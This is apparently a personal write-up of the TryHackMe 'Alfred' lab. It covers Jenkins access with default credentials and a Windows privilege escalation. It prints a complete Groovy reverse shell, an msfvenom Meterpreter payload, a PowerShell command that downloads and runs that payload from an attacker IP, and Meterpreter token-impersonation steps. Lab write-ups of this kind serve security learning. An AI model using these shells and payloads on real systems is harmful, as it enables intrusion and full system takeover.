+++
title = "Alfred - Web-pentesting - tryhackme"
date = "2026-12-08"
author = "Silent Resistor"
+++
sc
## 1. Recon and intial Foot hold.
- Nmap scan reveals the Jenkins hosted at 8080.
- It works with default creds: admin/admin
- Gone straight to script console, and executed below reverse shell groovy script: [Pure Groovy/Java Reverse Shell](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76) to get the shell.
    ```groovy
    String host="<attacker_ip>";
    int port=8044;
    String cmd="cmd.exe";
    Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
    ```

## 2. Priv Esc.
- follow the commands below
    ```bash
    # generate the payload and serve the http, and listner
    msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.137.71 LPORT=8080 -a x86 --encoder x86/shikata_ga_nai -f exe -o meta.exe
    python3 -m http.server
    msfconsole -q -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST 192.168.137.71; set LPORT 8080; exploit"

    # download it in the winodws using the webclient
    powershell -Command "(New-Object System.Net.WebClient).DownloadFile('http://192.168.137.71:8000/meta.exe', 'meta.exe')"
    .\meta.exe
    ```

- Hope you have the meterpreter shell now.
- Now that we have initial access, let's use `token impersonation` to gain system access.

- Windows uses tokens to ensure that accounts have the right privileges to carry out particular actions. Account tokens are assigned to an account when users log in or are authenticated. This is usually done by **LSASS.exe** (think of this as an authentication process).

- This access token consists of:
    - User SIDs(security identifier)
    - Group SIDs
    - Privileges

- There are two types of access tokens:

    - **Primary access tokens:** those associated with a user account that are generated on log on
    - **Impersonation tokens:** these allow a particular process to gain access to resources using the token of another (user/client) process

- For an impersonation token, there are different levels:

    - **SecurityAnonymous:** current user/client cannot impersonate another user/client
    - **SecurityIdentification:** current user/client can get the identity and privileges of a client but cannot impersonate the client
    - **SecurityImpersonation:** current user/client can impersonate the client's security context on the local system
    - **SecurityDelegation:** current user/client can impersonate the client's security context on a remote system

- Where the security context is a data structure that contains users' relevant security information.
- The privileges of an account(which are either given to the account when created or inherited from a group) allow a user to carry out particular actions. Here are the most commonly abused privileges:
    ```txt
    SeImpersonatePrivilege
    SeAssignPrimaryPrivilege
    SeTcbPrivilege
    SeBackupPrivilege
    SeRestorePrivilege
    SeCreateTokenPrivilege
    SeLoadDriverPrivilege
    SeTakeOwnershipPrivilege
    SeDebugPrivilege
    ```
- With `whoam /priv` in target machine, we can see that two privileges (`SeDebugPrivilege`, `SeImpersonatePrivilege`) are enabled. 
    ```bash
    # Let's use the `incognito` module that will allow us to exploit this vulnerability.
    Meterpreter> load incognito

    # To check which tokens are available, enter the list_tokens -g. 
    # We can see that the BUILTIN\Administrators token is available.
    Meterpreter> list_token -g

    #impersonating administator token
    Meterpreter> impersonate_token "BUILTIN\Administrators"

    # Even though we have a higher privileged token, you may not have the permissions of a privileged user. 
    # (this is due to the way Windows handles permissions - 
    # it uses the Primary Token of the process and not the impersonated token to determine what the process can or cannot do).

    # Ensure that we migrate to a process with correct permissions. 
    # The safest process to pick is the services.exe process. 
    Meterpreter> ps | grep services.exe 
    #  668  580   services.exe  x64   0        NT AUTHORITY\SYSTEM  C:\Windows\System32\services.exe
    Meterpreter> migrate 668
    Meterpreter> cat C:\Windows\system32\config\root.txt
    ```

